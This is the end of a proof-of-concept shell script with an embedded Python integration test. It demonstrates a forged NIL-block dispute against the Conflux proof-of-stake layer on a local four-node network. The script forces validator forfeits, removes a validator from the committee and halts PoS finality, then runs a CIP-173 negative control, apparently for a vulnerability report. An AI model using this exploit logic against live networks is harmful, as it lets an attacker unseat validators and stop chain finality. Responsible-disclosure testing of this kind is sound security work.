        print("Harness artifact, not the fabricated evidence. RE-RUN.")
    assert not collateral, f"collateral change on nodes {collateral} — re-run"
    print("\nattribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("FUND-PATH CORROBORATION (PoW-side mirror)")
    gv_after, gv_err2 = get_votes(v0["addr"])
    print(f"  PoSRegister.getVotes(victim): {gv_before} -> {gv_after}")
    if gv_err2:
        print(f"  (read unavailable: {gv_err2})")
    if gv_before and gv_after and gv_before[0] > 0:
        assert gv_after[1] == 0, "PoW-side unlocked must remain 0 after forfeit"
        assert gv_after[0] == gv_before[0], "registered votes must be unchanged"
        print(f"  PoW mirror: registered={gv_after[0]} unlocked={gv_after[1]}")
        print(f"  => impls/pos.rs locked() = registered - unlocked = "
              f"{gv_after[0] - gv_after[1]} (FULL)")
        print("  LABEL: CORROBORATION. Consistent with the forfeit; the permanent")
        print("         suppression is proven by the static fund chain ([0/7] PART 2)")
        print("         and by the in-process PoC at maturity (UnlockEvent=0).")
    else:
        print("  LABEL: mirror not readable for this genesis validator; the fund")
        print("         claim rests on the static chain + the in-process PoC.")
    if pow0:
        print("\n  Terminal failure mode of the fund path (documentation only):")
        withdraw_probe(pow0, 10 ** 18)
    print(flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\nIMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)
    copy_logs()

    if not PHASE2:
        banner("RESULT")
        print("  Forged NIL-block dispute committed on a live 4-node network.")
        print("  Only the targeted validator changed; excluded from the next term.")
        print("  Delivery: P2P mempool ingress proven wired ([0/7] PART 1).")
        print("  Fund:     PoS->PoW release path proven closed ([0/7] PART 2);")
        print("            maturity-level suppression proven by the in-process PoC.")
        print("  Boundary: PoW fund effects at maturity are not observed live here")
        print("            (~10080 views). See the timescale caveat in the audit.\n",
              flush=True)
        return

    banner("PHASE 2 — dispute the remaining validators, then observe HALT")
    rest = victims[1:]
    l2, att2 = sweep(rest, "node1-3")
    report(att2)
    if not l2:
        forensics("phase 2 sweep exhausted")
    assert l2, "disputes against the remaining validators never committed"
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  all forfeited mid-epoch {epA}; the verifier is CACHED, so the chain")
    print("  must still commit to the boundary. If it never advances, this run")
    print("  is INCONCLUSIVE and NO halt claim is made.", flush=True)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, ("epoch never advanced after the forfeits — halt-watch "
                   "meaningless; INCONCLUSIVE, not a halt")
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    h1 = int(client.pos_status()["latestCommitted"], 0)
    f1 = ctx_read(SEL_FINALIZED)
    w1 = ctx_read(SEL_EPOCHNUM)
    print(f"  user-facing before watch: finalizedEpochNumber={f1} epochNumber={w1}")
    print("  halt watch: PoW keeps mining; PoS epoch, committed height AND the")
    print("  user-facing finalizedEpochNumber must all freeze. Watching 60s...",
          flush=True)
    t_end = time.time() + 60
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    st = client.pos_status()
    epC, h2 = int(st["epoch"], 0), int(st["latestCommitted"], 0)
    f2, w2 = ctx_read(SEL_FINALIZED), ctx_read(SEL_EPOCHNUM)
    halted = (epC == epB and h2 == h1)
    print(f"  after watch: epoch {epB}->{epC}  committed {h1}->{h2}  halted={halted}")
    print(f"  user-facing after watch:  finalizedEpochNumber={f2} epochNumber={w2}",
          flush=True)
    assert (n2 == 0 or p2 == 0) and halted, \
        f"expected empty committee AND halt (members={n2} power={p2} halted={halted})"
    if f1 is not None and f2 is not None and w1 is not None and w2 is not None:
        assert f2 == f1, "finalizedEpochNumber must freeze when PoS finality halts"
        assert w2 > w1, "PoW epochNumber must keep advancing (PoW is alive)"
        print("\n  >>> USER-FACING HALT OBSERVED: any contract/dApp reading")
        print(f"      ConfluxContext.finalizedEpochNumber() is stuck at {f2}")
        print(f"      while PoW epochNumber advanced {w1} -> {w2}.")
    else:
        print("\n  (ConfluxContext unreadable; halt claim rests on pos_status.)")
    banner("RESULT")
    print("  All validators forfeited; empty committee; PoS finality STOPPED")
    print("  (OBSERVED: epoch, committed height, and the user-facing")
    print("   finalizedEpochNumber all frozen while PoW keeps advancing).\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
if grep -q "sync_blocks, int_to_hex)" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: RACE13 import bug present"; exit 1
fi
python -c "from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks" \
  || { echo "ERROR: framework imports unavailable"; exit 1; }
echo "    Test created (self-checks passed)"

TEST="$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"
run_mode() {                       # $1=label  $2=cip173  $3=tries
  local label="$1" cip="$2" tries="$3" i log rc
  echo ""
  echo "=================================================================="
  echo " RUN: $label   (pos_cip173_transition_view=$cip)"
  echo "=================================================================="
  for i in $(seq 1 "$tries"); do
    log="$OUT/$label-attempt-$i.txt"
    echo ""
    echo "--- $label attempt $i/$tries   (log: $log) ---"
    set +e
    POC_CIP173="$cip" pytest -q -s "$TEST" --tb=short --conflux-nocleanup > "$log" 2>&1
    rc=$?
    set -e
    grep -E "harness:|MODE:|dispute COMMITTED|force_propose OK=|dispute_ingress=|attribution:|victim present in committee:|IMPACT 1 CONFIRMED|UNCHANGED|RESULT:|COLLATERAL|equivocation-detection|halted=|getVotes|PoW mirror|USER-FACING HALT|AssertionError" \
         "$log" | sed 's/^/    /' || true
    if [ "$rc" -eq 0 ]; then
      echo "    >>> PASS on attempt $i"
      cp "$log" "$OUT/$label-PASS.txt"
      return 0
    fi
    echo "    >>> failed (exit $rc)"
  done
  return 1
}

echo "[6/7] VULNERABLE run — shipped default, fresh network per attempt..."
VULN_OK=0
run_mode "vulnerable" "max" "$TRIES" && VULN_OK=1 || true

CTRL_OK=-1
if [ "$CONTROL" = "1" ]; then
  echo ""
  echo "[7/7] NEGATIVE CONTROL — CIP-173 active, identical attack must be rejected..."
  CTRL_OK=0
  run_mode "control" "$POC_CIP173" "2" && CTRL_OK=1 || true
else
  echo "[7/7] control skipped (POC_CONTROL=0)"
fi

echo ""
echo "=================================================================="
echo " FINAL VERDICT"
echo "=================================================================="
[ "$VULN_OK" -eq 1 ] && echo " VULNERABLE : PASS  -> $OUT/vulnerable-PASS.txt" \
                     || echo " VULNERABLE : no clean run in $TRIES attempts"
case "$CTRL_OK" in
  1)  echo " FIXED      : PASS  -> $OUT/control-PASS.txt" ;;
  0)  echo " FIXED      : control did not pass (see $OUT/control-attempt-*.txt)" ;;
  *)  echo " FIXED      : skipped" ;;
esac
echo " CHAIN AUDIT: $OUT/delivery-chain.txt  (delivery 9 hops + fund 10 hops)"
echo ""
if [ "$VULN_OK" -eq 1 ] && [ "$CTRL_OK" -eq 1 ]; then
  echo " PAIRED PROOF CAPTURED: identical attack LANDS pre-CIP-173 and is"
  echo " REJECTED post-CIP-173 on the same 4-node topology. Attach all three"
  echo " artifacts to the report."
fi
echo ""
echo " If control fails at config validation, retry with a term boundary:"
echo "   POC_CIP173=10 ./poc.sh      (pos_round_per_term=10)"
echo " tmpdirs retained (--conflux-nocleanup). Reclaim: rm -rf /tmp/conflux_test_*"
echo "=================================================================="
[ "$VULN_OK" -eq 1 ] && exit 0 || exit 1
